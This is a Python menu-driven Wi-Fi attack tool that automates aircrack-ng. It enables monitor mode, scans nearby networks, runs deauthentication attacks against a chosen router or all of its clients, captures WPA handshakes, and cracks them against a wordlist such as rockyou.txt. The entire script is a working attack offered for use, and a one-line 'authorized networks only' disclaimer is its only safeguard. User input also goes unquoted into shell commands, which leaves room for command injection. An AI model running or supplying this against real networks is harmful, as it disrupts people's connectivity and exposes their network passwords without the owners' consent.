#!/usr/bin/env python3
import os
import sys
import time
import json
import subprocess

# Terminal Colors
RED = '\033[91m'
GREEN = '\033[92m'
YELLOW = '\033[93m'
BLUE = '\033[94m'
CYAN = '\033[96m'
RESET = '\033[0m'

CONFIG_FILE = "config.json"

def clear_screen():
    os.system('clear')

def show_banner():
    clear_screen()
    print(f"{BLUE}====================================================={RESET}")
    print(f"{GREEN}         AUTO DEAUTH TOOL - By MD. SAKIB AL HASAN    {RESET}")
    print(f"{BLUE}====================================================={RESET}")
    print(f"{YELLOW}[!] Disclaimer: Use only on authorized networks!{RESET}\n")

def check_root():
    if os.geteuid() != 0:
        print(f"{RED}[-] Error: This script must be run as root (sudo).{RESET}")
        sys.exit(1)

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, 'r') as f:
            return json.load(f)
    return {}

def save_config(key, value):
    config = load_config()
    config[key] = value
    with open(CONFIG_FILE, 'w') as f:
        json.dump(config, f)

def setup_monitor():
    iface = input(f"{YELLOW}Enter your WiFi Interface name (e.g., wlan0 or wlan1): {RESET}")
    print(f"\n{BLUE}[*] Killing interfering processes...{RESET}")
    os.system("sudo airmon-ng check kill")
    
    print(f"\n{BLUE}[*] Starting Monitor Mode on {iface}...{RESET}")
    os.system(f"sudo airmon-ng start {iface}")
    
    mon_iface = input(f"\n{YELLOW}Enter the NEW Monitor Interface name (e.g., wlan1mon): {RESET}")
    print(f"{GREEN}[+] Monitor mode active on {mon_iface}{RESET}")
    return mon_iface

def scan_networks():
    mon_iface = input(f"{YELLOW}Enter your Monitor Interface (e.g., wlan1mon): {RESET}")
    print(f"\n{BLUE}[*] Starting Scan... Press Ctrl+C to stop.{RESET}")
    time.sleep(2)
    try:
        os.system(f"sudo airodump-ng {mon_iface}")
    except KeyboardInterrupt:
        print(f"\n{GREEN}[+] Scan stopped.{RESET}")
        time.sleep(1)

def launch_attack():
    mon_iface = input(f"{YELLOW}Enter your Monitor Interface (e.g., wlan1mon): {RESET}")
    bssid = input(f"{YELLOW}Enter Target Router BSSID (e.g., D8:32:14:A3:D0:E8): {RESET}")
    channel = input(f"{YELLOW}Enter Target Channel (CH): {RESET}")
    
    print(f"\n{BLUE}[*] Locking {mon_iface} to channel {channel}...{RESET}")
    os.system(f"sudo iwconfig {mon_iface} channel {channel}")
    
    print(f"\n{BLUE}Select Attack Mode:{RESET}")
    print("  [1] Target a specific device (Requires Station MAC)")
    print("  [2] Target the entire network (All devices)")
    mode = input(f"{YELLOW}Enter choice (1 or 2): {RESET}")

    packets = input(f"{YELLOW}Enter number of packets (e.g., 100) or 0 for infinite: {RESET}")

    if mode == '1':
        station = input(f"{YELLOW}Enter Target Device (Station) MAC: {RESET}")
        cmd = f"sudo aireplay-ng --deauth {packets} -a {bssid} -c {station} {mon_iface}"
    else:
        cmd = f"sudo aireplay-ng --deauth {packets} -a {bssid} {mon_iface}"

    # Spawn a new terminal to capture the handshake in the background
    print(f"\n{CYAN}[*] Opening a new terminal to capture the handshake...{RESET}")
    capture_cmd = f"sudo airodump-ng -w capture --bssid {bssid} -c {channel} {mon_iface}"
    try:
        # Tries to open gnome-terminal, falls back to xterm
        subprocess.Popen(["gnome-terminal", "--", "bash", "-c", f"{capture_cmd}; exec bash"])
    except FileNotFoundError:
        subprocess.Popen(["xterm", "-e", f"{capture_cmd}"])

    print(f"\n{RED}[!] Launching Attack: {cmd}{RESET}")
    print(f"{YELLOW}Press Ctrl+C to stop the attack at any time.{RESET}\n")
    time.sleep(2)
    
    try:
        os.system(cmd)
    except KeyboardInterrupt:
        print(f"\n{GREEN}[+] Attack stopped by user.{RESET}")

def crack_password():
    print(f"\n{BLUE}--- CRACK HANDSHAKE PASSWORD ---{RESET}")
    cap_file = input(f"{YELLOW}Enter the .cap file name (e.g., capture-01.cap): {RESET}")
    
    if not os.path.exists(cap_file):
        print(f"{RED}[-] Error: {cap_file} not found in current directory.{RESET}")
        return

    config = load_config()
    saved_wordlist = config.get("wordlist", "")

    print(f"\n{BLUE}Select Wordlist Option:{RESET}")
    print("  [1] Use Default (rockyou.txt)")
    print("  [2] Use Custom Wordlist")
    if saved_wordlist:
        print(f"  [3] Use Saved Wordlist ({saved_wordlist})")
    
    choice = input(f"{YELLOW}Select (1/2/3): {RESET}")

    if choice == '1':
        wordlist = "/usr/share/wordlists/rockyou.txt"
    elif choice == '2':
        wordlist = input(f"{YELLOW}Enter custom wordlist path: {RESET}")
        save_config("wordlist", wordlist)
    elif choice == '3' and saved_wordlist:
        wordlist = saved_wordlist
    else:
        print(f"{RED}[-] Invalid choice or no saved wordlist.{RESET}")
        return

    if not os.path.exists(wordlist):
        print(f"{RED}[-] Error: Wordlist {wordlist} not found.{RESET}")
        return

    print(f"\n{RED}[!] Starting Aircrack-ng... This may take time.{RESET}")
    print(f"{YELLOW}Press Ctrl+C to stop the cracking process.{RESET}\n")
    time.sleep(2)
    
    cmd = f"aircrack-ng -w {wordlist} {cap_file}"
    
    try:
        os.system(cmd)
    except KeyboardInterrupt:
        print(f"\n{GREEN}[+] Cracking stopped by user.{RESET}")

def cleanup():
    mon_iface = input(f"{YELLOW}Enter your Monitor Interface to stop (e.g., wlan1mon): {RESET}")
    print(f"\n{BLUE}[*] Stopping Monitor Mode...{RESET}")
    os.system(f"sudo airmon-ng stop {mon_iface}")
    
    print(f"{BLUE}[*] Restarting Network Manager...{RESET}")
    os.system("sudo systemctl restart NetworkManager")
    print(f"{GREEN}[+] Cleanup complete. Internet should be restored.{RESET}")

def main():
    check_root()
    show_banner()
    
    while True:
        print(f"\n{BLUE}MAIN MENU:{RESET}")
        print("  [1] Setup Monitor Mode")
        print("  [2] Scan Networks")
        print("  [3] Deauth Attack + Auto Handshake Capture")
        print("  [4] Crack Password (Bruteforce)")
        print("  [5] Cleanup & Restore Internet")
        print("  [0] Exit")
        
        choice = input(f"\n{YELLOW}Select an option: {RESET}")
        
        if choice == '1':
            setup_monitor()
        elif choice == '2':
            scan_networks()
        elif choice == '3':
            launch_attack()
        elif choice == '4':
            crack_password()
        elif choice == '5':
            cleanup()
        elif choice == '0':
            print(f"{GREEN}Exiting... Goodbye MD. SAKIB AL HASAN!{RESET}")
            break
        else:
            print(f"{RED}Invalid choice. Try again.{RESET}")

if __name__ == "__main__":
    main()